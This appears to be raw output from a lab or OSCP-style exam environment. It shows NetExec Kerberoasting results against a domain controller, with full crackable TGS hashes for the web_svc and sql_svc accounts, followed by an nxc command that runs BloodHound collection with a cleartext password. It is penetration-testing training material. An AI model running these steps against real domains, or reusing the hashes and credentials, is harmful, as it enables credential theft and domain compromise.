LDAP        10.10.135.152   389    DC01             [*] sAMAccountName: web_svc, memberOf: [], pwdLastSet: 2022-11-11 02:11:19.795439, lastLogon: 2022-11-14 09:29:47.826775
LDAP        10.10.135.152   389    DC01             $krb5tgs$23$*web_svc$OSCP.EXAM$oscp.exam\web_svc*$879e4b068812bd260f710c16ecb83845$a44088cacdbad92a78c0b3eea75198fe4e8340fe7a02b7fa4ded174b9e75a7125444b06ae30330be4949901b7d7c38ce90b8cb8d299dc4ac8ba7e101d920d48aaf10c969590706116cc842c720da14a21299f284bf15a71bc49813d6f56f58c06cbccf4bdafc29852801e752795a7e63c35876e77b320fafd99c20de0f2bbadeadda5385cdcc3de3fda12c5f3210ade7af4cf9a17134a8aa70de4d7c9eabd16d3d04b92d98d049818f4081d7cbcc1dde37ab6d59bad7b9e276dd80af1b19527875c27d5e04e6b8099a0c606a5f9a621056618e6c38ad53d0cf15fbb666e884f692be2abb3bf7963104f7ee90a016abd2480258dda1f9fab3498fdb21461c551b70a87ec76ac833903f8de5c4661523733b8b03e1812fdc391735d3074e4cb42499c783663c4192069b6a3ebc74ceb5e2b78ec284edba5cda081c0da5d0d532775872d3824547ef89211320290a02d267e26e4a8d2ee7c9edfbc96e89078710d58bd69ae0c8162fb9febe08c2616d0ce752f45e0f899d681558e2fcaaff5a95452d48c891211bc05a418799a4e6e6ce82caa285b0b07d91072b16e26d94a698c0f90c333b7da6cc55f26e64f84050530c4d7703d8a59e3a9f7c037c96dd18de2ba38148aa07029d031668c1a6e7801dec7ef63f67994f4222d09575ed512af7f3d71e537e2c573ba449a6c6043d43fc9dee2796a3fa0b435e82bad82808b5a69da0ed01f8373d24ba0ddbb2f1afcf44385a2c9cb6d76fbf65367dd95c81e2344e256670fbdad8ba2929c62859d47abd7981c8e0ba23842deaab90127ce0d3420e9c64c352edfe8068449172ef9c024d3e4fa4f24cebb5b70a3e0c4c7227ad3e7a0703c1d17f190b2eab04a9b923716c8741add1b9c41dc646f0b17329003f3ed8c1d72d8d6a2ffc849eb03f9ad3d865cbfb64c54d9b1a78017e786b9d28507b0e066cfba0b948d7f7fa936d4f03db453c7b04c0e6ec37676bc59065555554384da3ca386dd0fc074fe2142d41d30375f312871e7ee4fa2b17681d077ed8b29aba1dbead33497f42af34f0c701c717680f1ba285b3e680473b139e6c1e03368613a35d5862dd288f487c5cc92a7b5ae1140b89688efddf8a55f3d1b424c5aa6b94b480fbfa9b79cd088d66d8889397d8239fc86d3669051077aa9d635ea3ee8f0a36fe33f59daa2f5dd88ecb17a78570582800c75231c42c69e2e3e9ea5b741f2a69e242c11b3e4e89c34e47dd739cad2752549e2f280fd1ad51265832d897ea5087b79905e70d8bb1d2f858b0057ded47f4e043a2221b2430e801e5be1d55094bd9510a5b338684289cb8ec6a89b1f034be393e7a2eed4e26747557805b1d5ca0ea60652db230050f3f51e1908cd8c8658cd40995813ad49127edee80e59200b0e7121648bc6aac65709e94a5349129509ce89dbbddba333478cc3e36ce309a5cf0a5d66e5602617d34f38b2fcc9bf3991d83767fea27                                                                                                                 
LDAP        10.10.135.152   389    DC01             [*] sAMAccountName: sql_svc, memberOf: [], pwdLastSet: 2022-12-05 05:30:05.841260, lastLogon: 2022-11-10 06:15:51.783016
LDAP        10.10.135.152   389    DC01             $krb5tgs$23$*sql_svc$OSCP.EXAM$oscp.exam\sql_svc*$565d4010dc478cba37048edd9f19d24f$cca53aeb6a3e68ba959cb435625898e795ed1ace8db258eb0d6e2253dc19efb8c45418eab5e112ad8f797928162bf92eb73107aab95802a82b305ec9309a6d17e21275d7a4fdb56f77c2b9ad980a4a8df0efc7d472b59db537f095c1f5ef70fe067af734ee2ec9536e8bb9386171bb658b446cc75090c65a5cea3f33b204f7f5e41900c8193885a9cd2ea0c9ee1abe302e0c95287b174f871ddeaed8f995a002852a4c8c0b5ce993c0027101a44f40ce997c27eaa3cecb9993e555e7a188743154051f2e82a9d7dd89d927bef7e15e9245844428f9d8e5c52f99f5222c9d32b67189cd1fe87da33a6b6f138a5fc8c658f0d44f6ccd9c3a864a310ff13b7dd0f561372e2eb1d5fb83f7cb948cb295f28dae8d4731b588807d3d6623e0a7e6e786bc4fdb2d7f7a00d1a7ed6fe5e47619c8620ce1330215db0b98813248215e4798c3ad9485322066407f5b167dc2c35c19c74591dc71637efbedca807a5b392a0f62110f710928ddad2921d125d4d548a4fac6441f56f911b8e763c07bd3a9224ae5788efbb930ac9f31fc08daed6314ba9343d85dd189e1a886a78362b74fef7ffd8982e0e8311b6a585357a850b1c23fe1049d5fbde768250a2670e665764f354e492deb30894d832ac25df6ea28e57f42648b80a9a8b81f702134514bb04472891fa39d8ce49ced9a69fb888d0c42d12cb1bbba79a3ddf6ac5e1f1a839a95e2cbecb491a9edd46fc18a0393a5f1462dc47d2a00d78cb4b64b4c7a2db1f5197a6c5086af7dac714d4878c6b02820852fec04a0349b53dca01c27d8f1d3d6144db55c9d8d3b8d8182a4f980d7f5e5834e882f3c4bdb7f81370555cde895a1d7fb33f3870e3164a79afa5bf42732093d10630548ac147e6298b737409d69c349510dcedbd113bbaf344fe3ae3b2e6f2c06d18bb21f8c6ec13fccc289f1ecee11766f48b74f7899e2d009c71f064bb795622c1fa02d870f6a786ad827d2d23bcf0318a626b7b74b533d0f5c6aec00bd0e24617cc9459f06f416cf520caeeb2f534d26e0356ab5b2bd5765882d0fb12982177ae446e19281de82e136086191ccb938c4d6256afbe062fbcca7f9a73cb58ca4352b68a4ca5729dd45e3a2a4fb75b2776d2acbed0d4e62177d7f7087b3a37080cba1a52703791bb91f3e40f3d8fa597c4b5eca646f8f80b6e0d1a5a62fd165e41156aee94a9b64b01fbbca54b188ec73edc38650b7769573cb0c304efd2b6bcc8ee285a62ebe9eac93758308402d571a4fdeded51a71789e105cde9230c902aa32a94852b70ab05ab8f2ad056faf38436aee26e56ef61263ad193fb50962fc2db4fbaef6294120cfc2c54b7422f51e0ec108c8713ad7cf9277a2b5796c842fa8d5b5a38571e57f8bbd802d2d4c928c44a268ce2b03b4c421fc4c75317d48b1a44917df51e884fefa178783601cb13b40d8daad6706c21572161b159951052e6c98f564336c47               

nxc ldap 10.10.135.152 -u Eric.Wallows -p 'EricLikesRunning800' --bloodhound -c all --dns-server 10.10.159.146
```
